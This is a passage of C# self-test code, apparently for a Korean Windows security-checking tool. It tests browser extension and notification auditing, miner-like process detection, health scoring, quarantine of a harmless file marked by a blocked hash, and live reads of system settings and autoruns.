                Check("브라우저: 프로필과 확장 찾기(기본 구성 요소 제외)", a.Profiles.Count == 1 && a.Extensions.Count == 2 && store != null && dev != null, a.Extensions.Count + "개, 오류 " + string.Join("; ", a.Errors.ToArray()));
                if (store != null) Check("브라우저: 확장 이름을 언어 파일에서 찾음", store.Name == "Sample Blocker" && store.Version == "1.2.3" && store.Enabled == true && store.Verdict == Verdict.Safe && store.AllSites, store.Name + ", 점수 " + store.Score);
                if (dev != null) Check("브라우저: 직접 불러온 확장을 주의로 판정", dev.Location == 4 && dev.Verdict == Verdict.Caution && dev.AllSites && dev.Enabled == true, "점수 " + dev.Score + " — " + string.Join(" / ", dev.Reasons.ToArray()));
                bool sb = false, notif = false, start = false;
                foreach (BrowserFinding f in a.Findings)
                {
                    if (f.Title.IndexOf("세이프 브라우징") >= 0 && f.Status == CheckStatus.Caution) sb = true;
                    if (f.Title.IndexOf("알림을 보낼 수 있는 사이트 1개") >= 0 && f.Detail == "news.example.com") notif = true;
                    if (f.Title.IndexOf("자동으로 여는 페이지") >= 0 && f.Detail.IndexOf("start.example.com") >= 0) start = true;
                }
                Check("브라우저: 보호 기능 꺼짐·알림 허용 사이트·시작 페이지 찾기", sb && notif && start, "항목 " + a.Findings.Count + "개");

                // 같은 프로필에 가짜 경고를 보낼 만한 사이트가 허용돼 있으면 '주의'로 올리고 그 사이트를 앞에 적습니다.
                File.WriteAllText(Path.Combine(profile, "Preferences"),
                    "{\"profile\":{\"content_settings\":{\"exceptions\":{\"notifications\":{\"https://news.example.com:443,*\":{\"setting\":1},\"https://win-prize-today.top:443,*\":{\"setting\":1},"
                    + "\"https://push-notification-center.com:443,*\":{\"setting\":1},\"https://denied-site.xyz:443,*\":{\"setting\":2}}}}}}", new UTF8Encoding(false));
                BrowserAudit a2 = new BrowserAudit();
                Browsers.ScanChromiumRoot("Chrome", root, a2, false);
                BrowserFinding fake = null;
                foreach (BrowserFinding f in a2.Findings) if (f.Title.IndexOf("가짜 경고를 보낼 수 있는 알림 허용 사이트") >= 0) fake = f;
                Check("브라우저: 가짜 경고를 보낼 만한 알림 허용 사이트가 있으면 주의로 알리고 지우는 길을 알려 줌(차단해 둔 사이트는 세지 않음)",
                    fake != null && fake.Status == CheckStatus.Caution && fake.Title.Contains("2개") && fake.Detail.Contains("win-prize-today.top") && fake.Detail.Contains("push-notification-center.com")
                    && !fake.Detail.Contains("denied-site") && !fake.Detail.Contains("news.example.com —") && fake.Advice.Contains("chrome://settings/content/notifications"), fake == null ? "항목 없음" : fake.Title + " / " + fake.Detail);

                string ff = Path.Combine(root, "ff");
                Directory.CreateDirectory(Path.Combine(ff, "abcd.default-release"));
                File.WriteAllText(Path.Combine(Path.Combine(ff, "abcd.default-release"), "extensions.json"),
                    "{\"addons\":[{\"id\":\"a@example\",\"type\":\"extension\",\"location\":\"app-profile\",\"version\":\"2.0\",\"active\":true,\"signedState\":2,\"defaultLocale\":{\"name\":\"Fox Add-on\"},\"sourceURI\":\"https://addons.mozilla.org/x.xpi\",\"userPermissions\":{\"permissions\":[\"tabs\"],\"origins\":[\"<all_urls>\"]}},"
                    + "{\"id\":\"theme@example\",\"type\":\"theme\",\"location\":\"app-profile\"},{\"id\":\"b@builtin\",\"type\":\"extension\",\"location\":\"app-builtin\"}]}", new UTF8Encoding(false));
                BrowserAudit b = new BrowserAudit();
                Browsers.ScanFirefoxRoot(ff, b);
                Check("브라우저: Firefox 확장 읽기(테마·기본 구성 요소 제외)", b.Extensions.Count == 1 && b.Extensions[0].Name == "Fox Add-on" && b.Extensions[0].Verdict == Verdict.Safe && b.Extensions[0].AllSites, b.Extensions.Count + "개");
            }
            finally { try { Remedy.DeleteFolder(root); } catch { } }
        }

        static string JsonString(string s)
        {
            return "\"" + s.Replace("\\", "\\\\").Replace("\"", "\\\"") + "\"";
        }

        static ProcSample Proc(int pid, string name, string path, double cpu, long memMb, double gpu)
        {
            ProcSample s = new ProcSample();
            s.Pid = pid; s.Name = name; s.Path = path; s.CpuPercent = cpu; s.MemBytes = memMb * 1024 * 1024; s.GpuPercent = gpu;
            return s;
        }

        void TestPerfLogic()
        {
            long total = 16L * 1024 * 1024 * 1024;
            List<ProcSample> samples = new List<ProcSample>();
            samples.Add(Proc(10, "browser", @"C:\Program Files\B\browser.exe", 3, 900, 2));
            samples.Add(Proc(11, "browser", @"C:\Program Files\B\browser.exe", 5, 1300, 6));
            samples.Add(Proc(12, "browser", @"C:\Program Files\B\browser.exe", -1, 800, -1));
            samples.Add(Proc(20, "svc", "", 1, 50, 0));
            samples.Add(Proc(30, "helper", @"C:\Users\u\AppData\Local\Temp\helper.exe", 62, 300, 0));
            List<ProcGroup> groups = PerfRules.Group(samples, total);
            ProcGroup browser = null, helper = null;
            foreach (ProcGroup g in groups) { if (g.Name == "browser") browser = g; if (g.Name == "helper") helper = g; }
            Check("성능: 같은 프로그램의 프로세스를 묶어 합산", groups.Count == 3 && browser != null && browser.Count == 3 && Math.Abs(browser.CpuPercent - 8) < 0.01 && browser.MemBytes == 3000L * 1024 * 1024 && browser.Pids.Count == 3, groups.Count + "묶음");
            Check("성능: 부담이 큰 순서로 정렬", groups[0] == helper, groups[0].Name);
            FileCheckResult f = Sample(SignatureStatus.Unsigned, true);
            f.SuspiciousLocation = true;
            Scoring.Apply(f);
            helper.File = f;
            PerfRules.Judge(helper, total);
            Check("성능: 서명 없는 프로그램이 임시 폴더에서 CPU를 크게 쓰면 채굴 의심", helper.Verdict == Verdict.Danger && helper.Note.IndexOf("채굴") >= 0, helper.Note);
            PerfRules.Judge(browser, total);
            Check("성능: 메모리를 많이 쓰는 정상 프로그램은 안전(메모만)", browser.Verdict == Verdict.Safe && browser.Note.IndexOf("메모리") >= 0, browser.Note);
            SystemPerf sys = new SystemPerf();
            sys.MemTotal = total; sys.MemUsed = (long)(total * 0.9); sys.CpuPercent = 85; sys.LowestFreePercent = 6; sys.LowestFreeDrive = "C:"; sys.UptimeHours = 24 * 12;
            List<string> rec = PerfRules.Recommend(sys, groups, 14, 11);
            Check("성능: 권장 조치(메모리·CPU·의심 프로그램·시작 프로그램·디스크·재시작)", rec.Count == 6, rec.Count + "개");
            SystemPerf calm = new SystemPerf();
            calm.MemTotal = total; calm.MemUsed = total / 3; calm.CpuPercent = 5; calm.LowestFreePercent = 60; calm.UptimeHours = 5;
            List<ProcGroup> none = new List<ProcGroup>();
            Check("성능: 문제가 없으면 없다고 말함", PerfRules.Recommend(calm, none, 3, 1).Count == 1, null);
            Check("크기 표시", PerfRules.Size(1536L * 1024 * 1024) == "1.5 GB" && PerfRules.Size(200L * 1024 * 1024) == "200 MB" && PerfRules.Size(-1) == "-", PerfRules.Size(1536L * 1024 * 1024));
            int pid; string type;
            Check("GPU 카운터 이름 해석", Perf.ParseGpuInstance("pid_1234_luid_0x00000000_0x0000C3D5_phys_0_eng_0_engtype_3D", out pid, out type) && pid == 1234 && type == "3D" && !Perf.ParseGpuInstance("_Total", out pid, out type), null);
            Check("필수 프로세스 보호", Perf.IsCritical("csrss") && Perf.IsCritical("LSASS") && !Perf.IsCritical("notepad"), null);
        }

        void TestAuditLogic()
        {
            List<HardeningItem> hard = new List<HardeningItem>();
            hard.Add(HardeningRules.Firewall(1, 1, 0, false));     // 취약, 가중치 15
            hard.Add(HardeningRules.RemoteDesktop(0, 1));          // 주의, 가중치 8
            hard.Add(HardeningRules.Uac(1, 5));                    // 양호
            hard.Add(HardeningRules.SecureBoot(null));             // 확인 불가
            int score = HealthScore.Compute(hard, null, null, null, 0, 0);
            Check("종합 점수: 취약은 가중치만큼, 주의는 절반, 확인 불가는 깎지 않음", score == 100 - 15 - 4, score + "점");
            Check("종합 점수: 위험 파일", HealthScore.Compute(null, null, null, null, 1, 0) == 80 && HealthScore.Compute(null, null, null, null, 10, 0) == 60, null);
            Check("등급", HealthScore.Grade(90) == "양호" && HealthScore.Grade(70) == "주의" && HealthScore.Grade(40) == "위험", null);

            AuditResult a = new AuditResult();
            a.Hardening = hard;
            FileCheckResult bad = Sample(SignatureStatus.Unsigned, true);
            bad.Path = @"C:\Users\u\Downloads\<b>x</b>.exe";
            bad.HashBlocked = true;
            Scoring.Apply(bad);
            a.Files.Add(bad);
            AutorunEntry e = new AutorunEntry();
            e.Kind = AutorunKind.RunKey; e.Location = "HKCU"; e.Name = "X"; e.Command = bad.Path; e.File = bad;
            AutorunRules.Evaluate(e, null);
            a.Autoruns.Add(e);
            a.Finished = a.Started.AddSeconds(42);
            a.Threats = Auditor.BuildThreats(a);
            Check("발견 목록: 같은 파일은 한 번만, 위험한 것부터", a.Threats.Count == 3 && a.Threats[0].Verdict == Verdict.Danger && a.Threats[a.Threats.Count - 1].Verdict == Verdict.Caution && a.DangerCount == 2 && a.CautionCount == 1,
                a.Threats.Count + "개: " + a.Threats[0].Category);
            string text = Auditor.ToText(a), html = Auditor.ToHtml(a);
            Check("결과 보고서(글·HTML)", text.IndexOf("== 발견한 문제 (3) ==") >= 0 && html.IndexOf("<table>") >= 0 && html.IndexOf("&lt;b&gt;x&lt;/b&gt;") >= 0 && html.IndexOf("<b>x</b>") < 0, null);
        }

        void TestSettings()
        {
            string dir = NewTempDir();
            try
            {
                string file = Path.Combine(Path.Combine(dir, "sub"), "settings.txt");
                Settings s = new Settings(file);
                Check("설정: 없으면 기본값", s.GetBool("a", true) && !s.GetBool("b", false) && s.Get("c", "기본") == "기본", null);
                s.SetBool("a", false);
                s.Set("c", "값 = 그대로");
                Check("설정: 저장", s.Save(), null);
                Settings again = new Settings(file);
                Check("설정: 다시 읽기", !again.GetBool("a", true) && again.Get("c", "") == "값 = 그대로", again.Get("c", ""));
            }
            finally { try { Remedy.DeleteFolder(dir); } catch { } }
        }

        void TestExecutablesOnly()
        {
            string dir = NewTempDir();
            try
            {
                File.WriteAllText(Path.Combine(dir, "note.txt"), "hello");
                File.WriteAllText(Path.Combine(dir, "run.cmd"), "@echo off\r\necho selftest\r\n", Encoding.ASCII);
                File.WriteAllBytes(Path.Combine(dir, "photo.jpg"), FakePe());
                File.WriteAllBytes(Path.Combine(dir, "real.png"), new byte[] { 0x89, 0x50, 0x4E, 0x47, 1, 2, 3 });
                Directory.CreateDirectory(Path.Combine(dir, "skip"));
                File.WriteAllText(Path.Combine(Path.Combine(dir, "skip"), "inner.cmd"), "echo x", Encoding.ASCII);

                AppConfig cfg = new AppConfig();
                cfg.DetectRules = AppConfig.BuiltInRules();
                cfg.ExcludePaths.Add(Path.Combine(dir, "skip"));
                EnvironmentInfo env = EnvironmentInfo.Detect();
                Scanner sc = new Scanner(cfg, env);
                sc.UseDefender = false;
                sc.UseAmsi = false;
                sc.ExecutablesOnly = true;
                List<string> files = sc.Enumerate(new string[] { dir }, null);
                Check("실행 파일만 검사: 스크립트와 '그림인 척하는 실행 파일'만 고르고 제외 폴더는 건너뜀", files.Count == 2, files.Count + "개");
                sc.KeepSafe = false;
                List<FileCheckResult> rs = sc.Run(new string[] { dir }, null, null, null);
                Check("안전 판정은 개수만 세고 목록에 쌓지 않음", sc.CheckedCount == 2 && rs.Count == 1 && rs[0].Path.EndsWith("photo.jpg") && rs[0].Verdict != Verdict.Safe && sc.SafeCount == 1,
                    "검사 " + sc.CheckedCount + ", 목록 " + rs.Count + (rs.Count > 0 ? ", " + rs[0].VerdictText + " " + rs[0].Score : ""));
                string cmd = Path.Combine(dir, "run.cmd");
                FileCheckResult first = sc.CheckSingle(cmd, false), second = sc.CheckSingle(cmd, false);
                Check("같은 파일은 앞선 결과를 다시 씀", object.ReferenceEquals(first, second) && first.Sha256 != null && first.Sha256.Length == 64, null);
                File.AppendAllText(cmd, "rem changed\r\n");
                File.SetLastWriteTimeUtc(cmd, DateTime.UtcNow.AddSeconds(5));
                Check("파일이 바뀌면 다시 점검", !object.ReferenceEquals(first, sc.CheckSingle(cmd, false)), null);
            }
            finally { try { Remedy.DeleteFolder(dir); } catch { } }
        }

        void TestGuard()
        {
            string dir = NewTempDir(), qdir = NewTempDir();
            SecurityCheck.Engine.Guard g = null;
            try
            {
                // 무해한 내용의 파일을 "차단 목록에 있는 해시"로 등록해 위험 판정을 만들어 냅니다(해로운 내용을 디스크에 쓰지 않기 위함).
                string content = "@echo off\r\nrem SecurityCheck selftest sample " + Guid.NewGuid().ToString("N") + "\r\n";
                byte[] bytes = Encoding.ASCII.GetBytes(content);
                string sha;
                using (System.Security.Cryptography.SHA256 h = System.Security.Cryptography.SHA256.Create()) sha = QuarantineStore.ToHex(h.ComputeHash(bytes));
                AppConfig cfg = new AppConfig();
                cfg.DetectRules = AppConfig.BuiltInRules();
                cfg.BlockedHashes[sha] = true;
                Scanner sc = new Scanner(cfg, EnvironmentInfo.Detect());
                sc.UseDefender = false;
                sc.UseAmsi = false;
                QuarantineStore store = new QuarantineStore(qdir);
                g = new SecurityCheck.Engine.Guard(sc, cfg, store);
                g.WatchProcesses = false;
                g.WatchAutoruns = false;
                g.AutoQuarantine = true;
                g.Folders.Add(dir);
                List<GuardEvent> events = new List<GuardEvent>();
                g.Event += delegate(GuardEvent ev) { lock (events) events.Add(ev); };
                g.Start();
                Thread.Sleep(300);
                string target = Path.Combine(dir, "sample-blocked.cmd"), safe = Path.Combine(dir, "sample-safe.cmd"), ignored = Path.Combine(dir, "memo.txt");
                File.WriteAllText(ignored, "hello");
                File.WriteAllText(safe, "@echo off\r\necho safe\r\n", Encoding.ASCII);
                File.WriteAllBytes(target, bytes);
                GuardEvent danger = null, safeEv = null;
                for (int i = 0; i < 150 && (danger == null || safeEv == null); i++)
                {
                    Thread.Sleep(100);
                    lock (events)
                        foreach (GuardEvent ev in events)
                        {
                            if (ev.Kind != "파일") continue;
                            if (ev.Subject == target) danger = ev;
                            if (ev.Subject == safe) safeEv = ev;
                        }
                }
                Check("실시간 감시: 새 파일을 알아채고 점검", danger != null && safeEv != null, "기록 " + events.Count + "건, 확인한 파일 " + g.FilesChecked + "개");
                if (danger != null)
                {
                    Check("실시간 감시: 차단 목록의 파일을 위험으로 판정", danger.Verdict == Verdict.Danger, danger.Message);
                    Check("실시간 감시: 위험 파일을 자동으로 격리", danger.Action == "격리함으로 옮김" && !File.Exists(target) && store.List().Count == 1, danger.Action);
                }
                if (safeEv != null) Check("실시간 감시: 평범한 파일은 안전으로 두고 건드리지 않음", safeEv.Verdict == Verdict.Safe && File.Exists(safe) && safeEv.Action == "", safeEv.Message);
                bool sawTxt = false;
                lock (events) foreach (GuardEvent ev in events) if (ev.Subject == ignored) sawTxt = true;
                Check("실시간 감시: 실행되지 않는 일반 글 파일은 검사하지 않음", !sawTxt, null);
                g.Stop();
                Check("실시간 감시: 중지", !g.Running, null);
            }
            finally
            {
                try { if (g != null) g.Dispose(); } catch { }
                try { Remedy.DeleteFolder(dir); } catch { }
                try { Remedy.DeleteFolder(qdir); } catch { }
            }
        }

        // ====================================================================
        // Windows 연동
        // ====================================================================

        /// <summary>
        /// 실제 Windows에서: 레지스트리 쓰기·되돌리기를 이 프로그램 전용 시험 키에서 해 보고, 방화벽·Guest·공유를 읽어 봅니다.
        /// 사용자의 실제 설정은 바꾸지 않습니다.
        /// </summary>
        void TestSettingFixLive()
        {
            SystemSettings s = new SystemSettings();
            const string key = @"Software\Shieldillo\SelfTest";
            string name = "v" + Guid.NewGuid().ToString("N").Substring(0, 8);
            try
            {
                Check("레지스트리: 없는 값은 null", !s.GetDword(false, key, name).HasValue, null);
                s.SetDword(false, key, name, 255);
                Check("레지스트리: 쓰고 다시 읽기", s.GetDword(false, key, name) == 255, null);
                s.DeleteValue(false, key, name);
                Check("레지스트리: 지우기", !s.GetDword(false, key, name).HasValue, null);
            }
            finally
            {
                try { Microsoft.Win32.Registry.CurrentUser.DeleteSubKeyTree(@"Software\Shieldillo\SelfTest", false); } catch { }
            }
            bool?[] fw = s.GetFirewall();
            Check("방화벽 상태 읽기(세 가지 네트워크)", fw != null && fw.Length == 3, fw == null ? "null" : (fw[0] + ", " + fw[1] + ", " + fw[2]));
            bool? guest = null; string guestError = null;
            try { guest = s.GuestEnabled(); } catch (Exception e) { guestError = e.GetType().Name; }
            Check("Guest 계정 상태 읽기", guestError == null, guestError ?? ("Guest 켜짐=" + (guest.HasValue ? guest.Value.ToString() : "계정 없음")));
            List<ShareInfo> shares = null; string shareError = null;
            try { shares = SystemSettings.ListShares(); } catch (Exception e) { shareError = e.GetType().Name; }
            Check("공유 폴더 목록 읽기", shareError == null, shareError ?? ("일반 공유 " + shares.Count + "개"));
            List<HardeningItem> items = Hardening.Run(null);
            Check("PC 설정 점검에 공유 폴더 항목 포함", items.Exists(delegate(HardeningItem h) { return h.Id == "shares"; }), "항목 " + items.Count + "개");
        }

        void RunNewWindowsTests(EnvironmentInfo env)
        {
            Guard("Windows API", TestNative);
            Guard("이벤트 기록 읽기", TestEventLogsLive);
            Guard("백신 감독·사건 신호 읽기", TestAvAndIncidentsLive);
            Guard("클라우드·감사 정책·앞 창 읽기", TestCloudLive);
            Guard("바로 가기 읽기", TestShortcut);
            Guard("PC 설정 읽기", TestHardeningLive);
            Guard("PC 설정 조치(Windows)", TestSettingFixLive);
            Guard("자동 실행 항목 읽기", delegate { TestAutorunsLive(env); });
            Guard("브라우저 읽기", TestBrowsersLive);
            Guard("성능 측정", delegate { TestPerfLive(env); });
        }

        void TestNative()
        {
            int pid = System.Diagnostics.Process.GetCurrentProcess().Id;
            string me = Native.ProcessPath(pid);
            Check("프로세스 경로 읽기", string.Equals(me, Application.ExecutablePath, StringComparison.OrdinalIgnoreCase), me ?? "null");
            long total, used;
            Check("메모리 사용량 읽기", Native.Memory(out total, out used) && total > 0 && used > 0 && used < total, PerfRules.Size(used) + " / " + PerfRules.Size(total));
            long busy, all;
            Check("CPU 누적 시간 읽기", Native.CpuTimes(out busy, out all) && all > 0 && busy >= 0 && busy <= all, null);
            Check("켠 뒤 지난 시간", Native.UptimeHours() > 0, Native.UptimeHours().ToString("0.0") + "시간");
            string dl = Native.DownloadsFolder();
            Check("다운로드 폴더 위치", Directory.Exists(dl), dl);

            string dir = NewTempDir();
            try
            {
                string f = Path.Combine(dir, "from-internet.txt");
                File.WriteAllText(f, "hello");
                int zone; string src;
                Check("인터넷 표시가 없는 파일", !Native.ReadZone(f, out zone, out src), null);
                if (!Native.WriteZoneForTest(f, "[ZoneTransfer]\r\nZoneId=3\r\nHostUrl=https://example.invalid/a.txt\r\n"))
                    Skip("인터넷 표시 읽기", "이 드라이브에는 표시를 붙일 수 없음(NTFS가 아님)");
                else Check("인터넷 표시 읽기", Native.ReadZone(f, out zone, out src) && zone == 3 && src == "https://example.invalid/a.txt", "zone " + zone + ", " + src);
            }
            finally { try { Remedy.DeleteFolder(dir); } catch { } }
        }

        void TestShortcut()
        {
            string dir = NewTempDir();
            object shell = null, link = null;
            try
            {
                string lnk = Path.Combine(dir, "selftest.lnk");
                string notepad = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "notepad.exe");
                Type t = Type.GetTypeFromProgID("WScript.Shell");
                if (t == null) { Skip("바로 가기 읽기", "WScript.Shell을 쓸 수 없음"); return; }
                shell = Activator.CreateInstance(t);
                link = t.InvokeMember("CreateShortcut", System.Reflection.BindingFlags.InvokeMethod, null, shell, new object[] { lnk });
                link.GetType().InvokeMember("TargetPath", System.Reflection.BindingFlags.SetProperty, null, link, new object[] { notepad });
                link.GetType().InvokeMember("Arguments", System.Reflection.BindingFlags.SetProperty, null, link, new object[] { "\"a b.txt\" /x" });
                link.GetType().InvokeMember("Save", System.Reflection.BindingFlags.InvokeMethod, null, link, new object[0]);
                ShortcutInfo s = Shortcuts.Resolve(lnk);
                Check("바로 가기의 대상과 인수 읽기", s != null && string.Equals(s.Target, notepad, StringComparison.OrdinalIgnoreCase) && s.Arguments == "\"a b.txt\" /x", s == null ? "null" : s.Target + " | " + s.Arguments);
            }
            finally
            {
                try { if (link != null) System.Runtime.InteropServices.Marshal.ReleaseComObject(link); } catch { }
                try { if (shell != null) System.Runtime.InteropServices.Marshal.ReleaseComObject(shell); } catch { }
                try { Remedy.DeleteFolder(dir); } catch { }
            }
        }

        void TestHardeningLive()
        {
            DateTime t0 = DateTime.Now;
            List<string> names = new List<string>();
            foreach (InstalledProgram p in Inventory.ListPrograms(AppConfig.Load(Program.ConfigDir))) names.Add(p.Name);
            List<HardeningItem> items = Hardening.Run(names);
            int unknown = 0;
            foreach (HardeningItem h in items) if (h.Status == CheckStatus.Unknown) unknown++;
            Check("PC 설정 " + items.Count + "개 항목 읽기", items.Count >= 20, "확인 불가 " + unknown + "개, " + (DateTime.Now - t0).TotalSeconds.ToString("0.0") + "초");
            foreach (HardeningItem h in items) Line("  [" + HardeningItem.StatusText(h.Status) + "] " + h.Title + " — " + h.Detail);
            Check("확인 불가가 절반을 넘지 않음", unknown * 2 < items.Count, unknown + "/" + items.Count);
        }

        void TestAutorunsLive(EnvironmentInfo env)
        {
            AppConfig cfg = AppConfig.Load(Program.ConfigDir);
            Scanner sc = new Scanner(cfg, env);
            sc.UseDefender = false;
            sc.UseAmsi = false;
            List<string> errors = new List<string>();
            DateTime t0 = DateTime.Now;
            List<AutorunEntry> list = Autoruns.Collect(sc, cfg, null, null, errors);
            int[] kinds = new int[6];
            int withFile = 0, missing = 0, noTarget = 0, risky = 0, ms = 0;
            foreach (AutorunEntry e in list)
            {
                kinds[(int)e.Kind]++;
                if (e.File != null) withFile++; else if (e.TargetMissing) missing++; else noTarget++;
                if (e.Verdict != Verdict.Safe) risky++;
                if (e.MicrosoftSigned) ms++;
            }
            string detail = "Run " + kinds[0] + ", 시작프로그램 폴더 " + kinds[1] + ", 예약 작업 " + kinds[2] + ", 서비스 " + kinds[3] + ", 드라이버 " + kinds[4] + ", 시스템 설정 " + kinds[5]
                + " · 대상 파일 확인 " + withFile + ", 대상 없음 " + missing + ", 대상 특정 불가 " + noTarget + " · Microsoft 서명 " + ms + " · 위험·주의 " + risky + " · " + (DateTime.Now - t0).TotalSeconds.ToString("0.0") + "초";
            Check("자동 실행 항목 " + list.Count + "개 읽기", list.Count > 20, detail);
            Check("서비스·드라이버 읽기", kinds[3] > 10 && kinds[4] > 10, "서비스 " + kinds[3] + ", 드라이버 " + kinds[4]);
            Check("예약 작업 읽기", kinds[2] > 5, "작업 " + kinds[2] + "개");
            Check("대부분의 항목에서 대상 파일을 찾음", withFile * 10 >= list.Count * 7, withFile + "/" + list.Count);
            Check("Windows 기본 항목이 Microsoft 서명으로 확인됨", ms > 20, ms + "개");
            foreach (string err in errors) Line("  알림: " + err);
            int shown = 0;
            foreach (AutorunEntry e in list)
            {
                if (e.Verdict == Verdict.Safe || shown >= 12) continue;
                shown++;
                Line("  [" + Labels.Of(e.Verdict) + " " + e.Score + "] " + e.KindText + " | " + e.Name + " | " + e.Command + " | " + string.Join(" / ", e.Reasons.ToArray()));
            }
            Dictionary<string, string> quick = Autoruns.QuickSnapshot();
            Check("감시용 가벼운 목록", Math.Abs(quick.Count - (kinds[0] + kinds[1])) <= 2, quick.Count + "개");
        }

        void TestBrowsersLive()
        {
            BrowserAudit a = Browsers.Run(Hardening.IsDomainJoined());
            int risky = 0, named = 0;
            foreach (BrowserExtension x in a.Extensions)
            {
                if (x.Verdict != Verdict.Safe) risky++;
                if (!string.IsNullOrEmpty(x.Name) && !x.Name.StartsWith("__MSG_")) named++;
            }
            if (a.Profiles.Count <= 1 && a.Extensions.Count == 0) Skip("브라우저 프로필 읽기", "이 PC에서 지원하는 브라우저 프로필을 찾지 못함 — " + string.Join(" · ", a.Profiles.ToArray()));
            else
            {
                Check("브라우저 프로필 읽기", a.Errors.Count == 0, string.Join(" · ", a.Profiles.ToArray()) + (a.Errors.Count > 0 ? " · 오류: " + string.Join("; ", a.Errors.ToArray()) : ""));
                Check("확장 " + a.Extensions.Count + "개의 이름 해석", named == a.Extensions.Count, "이름 확인 " + named + "/" + a.Extensions.Count + ", 위험·주의 " + risky + ", 설정 항목 " + a.Findings.Count + "개");
            }
            foreach (BrowserExtension x in a.Extensions)
                Line("  [" + Labels.Of(x.Verdict) + " " + x.Score + "] " + x.Browser + "/" + x.Profile + " | " + x.Name + " " + x.Version + " | " + (x.Enabled == null ? "?" : x.Enabled == true ? "사용" : "꺼짐") + " | " + ExtensionRisk.LocationText(x.Location) + " | 권한 " + x.PermissionLevel);
            foreach (BrowserFinding f in a.Findings) Line("  [" + HardeningItem.StatusText(f.Status) + "] " + f.Browser + " " + f.Profile + " | " + f.Title);
        }

        void TestPerfLive(EnvironmentInfo env)
        {
            AppConfig cfg = AppConfig.Load(Program.ConfigDir);
            Scanner sc = new Scanner(cfg, env);
            sc.UseDefender = false;
            sc.UseAmsi = false;
            PerfSnapshot p = Perf.Measure(1500, sc, 0, 0, null);
            SystemPerf s = p.System;
            int cpuKnown = 0, withPath = 0;
            foreach (ProcSample x in p.Samples) { if (x.CpuPercent >= 0) cpuKnown++; if (!string.IsNullOrEmpty(x.Path)) withPath++; }
            Check("프로세스 " + p.Samples.Count + "개 측정", p.Samples.Count > 20 && cpuKnown * 10 >= p.Samples.Count * 8, "CPU 확인 " + cpuKnown + ", 경로 확인 " + withPath + " · " + s.CpuSource);
            Check("전체 CPU·메모리", s.CpuPercent >= 0 && s.CpuPercent <= 100 && s.MemTotal > 0, "CPU " + s.CpuPercent.ToString("0") + "% (" + s.CpuName + "), 메모리 " + PerfRules.Size(s.MemUsed) + " / " + PerfRules.Size(s.MemTotal));
            if (s.GpuPercent < 0) Skip("GPU 사용률", s.GpuNote + (s.GpuName.Length > 0 ? " (" + s.GpuName + ")" : ""));
            else Check("GPU 사용률", s.GpuPercent <= 100, "GPU " + s.GpuPercent.ToString("0") + "% (" + s.GpuName + ")");
            Check("드라이브 남은 공간", s.Drives.Count > 0, string.Join(" · ", s.Drives.ToArray()));
            int shown = 0;
            foreach (ProcGroup g in p.Groups)
            {
                if (shown++ >= 8) break;
                Line("  " + g.Name + " ×" + g.Count + " | CPU " + (g.CpuKnown ? g.CpuPercent.ToString("0.0") + "%" : "-") + " | 메모리 " + PerfRules.Size(g.MemBytes) + " | GPU " + (g.GpuKnown ? g.GpuPercent.ToString("0") + "%" : "-")
                    + " | " + (g.File == null ? (g.Path.Length == 0 ? "경로 확인 불가(보호된 프로세스)" : "서명 확인 안 함") : (g.File.Signer ?? "서명 " + Labels.Of(g.File.Signature))) + (g.Note.Length > 0 ? " | " + g.Note : ""));
            }
            foreach (string r in p.Recommendations) Line("  권장: " + r);
            foreach (string e in p.Errors) Line("  알림: " + e);
        }
    }
}
